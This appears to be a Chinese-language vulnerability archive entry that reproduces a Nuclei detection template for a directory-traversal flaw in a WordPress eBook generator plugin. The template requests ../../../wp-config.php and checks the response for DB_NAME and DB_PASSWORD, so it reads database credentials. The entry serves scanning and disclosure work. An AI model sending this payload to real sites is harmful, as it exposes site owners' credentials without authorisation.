---
title: 'aspose-file-download: Wordpress Aspose Cloud eBook Generator - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: aspose-file-download
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/aspose-file-download.yaml
biupoc_url: https://poc.biu.life/ti/NKzEZjov-gzQb_zDlc6LhQZcv0AV_llyr1V5m_XiA6anZYZ3-N3-UOmICT6wWxSVgKtXU_ix-bkQf1HWNGTWpME0tmc3z1e6dj2RqFUBwGQOlW1eOcx3t9UR0057xy-RT-Iy
references:
- https://wpscan.com/vulnerability/5ce99ca5-d68c-45a2-a84b-f5d1dc66f8ad/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-aspose-cloud-ebook-generator-arbitrary-file-download-1-0
- https://s4e.io/tools/wordpress-aspose-cloud-ebook-generator-local-file-inclusion
- https://cxsecurity.com/issue/WLB-2015030189
- https://patchstack.com/database/wordpress/plugin/aspose-pdf-exporter/vulnerability/wordpress-aspose-pdf-exporter-plugin-1-9-arbitrary-file-download
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/aspose-cloud-ebook-generator/aspose-cloud-ebook-generator-10-directory-traversal
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-aspose-cloud-ebook-generator-arbitrary-file-download-1-0/
- https://wpscan.com/plugin/aspose-cloud-ebook-generator/
---

# aspose-file-download: Wordpress Aspose Cloud eBook Generator - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NKzEZjov-gzQb_zDlc6LhQZcv0AV_llyr1V5m_XiA6anZYZ3-N3-UOmICT6wWxSVgKtXU_ix-bkQf1HWNGTWpME0tmc3z1e6dj2RqFUBwGQOlW1eOcx3t9UR0057xy-RT-Iy) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：aspose-file-download
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Wordpress Aspose Cloud eBook Generator is vulnerable to local file inclusion.

## PoC

```yaml
id: aspose-file-download

info:
  name: Wordpress Aspose Cloud eBook Generator - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: Wordpress Aspose Cloud eBook Generator is vulnerable to local file inclusion.
  reference:
    - https://wpscan.com/vulnerability/7866
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: aspose,ebook,wpscan,wordpress,wp-plugin,lfi,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/aspose-cloud-ebook-generator/aspose_posts_exporter_download.php?file=../../../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402201061f9a0f7630623e73dd410dffcb9ac7339e46ec1a908e44a9f30cc09da3757022021b65d6a974fe502f53f898b3e0c3650e561b07539c45a1a2371a1f0cbd1ae92:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aspose-file-download-wordpress-aspose-cloud-ebook-generator-local-file-inclusion.yaml`](../../pocs/2025/2025_aspose-file-download-wordpress-aspose-cloud-ebook-generator-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/aspose-file-download.yaml
- https://wpscan.com/vulnerability/5ce99ca5-d68c-45a2-a84b-f5d1dc66f8ad/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-aspose-cloud-ebook-generator-arbitrary-file-download-1-0
- https://s4e.io/tools/wordpress-aspose-cloud-ebook-generator-local-file-inclusion
- https://cxsecurity.com/issue/WLB-2015030189
- https://patchstack.com/database/wordpress/plugin/aspose-pdf-exporter/vulnerability/wordpress-aspose-pdf-exporter-plugin-1-9-arbitrary-file-download
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/aspose-cloud-ebook-generator/aspose-cloud-ebook-generator-10-directory-traversal
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-aspose-cloud-ebook-generator-arbitrary-file-download-1-0/
- https://wpscan.com/plugin/aspose-cloud-ebook-generator/
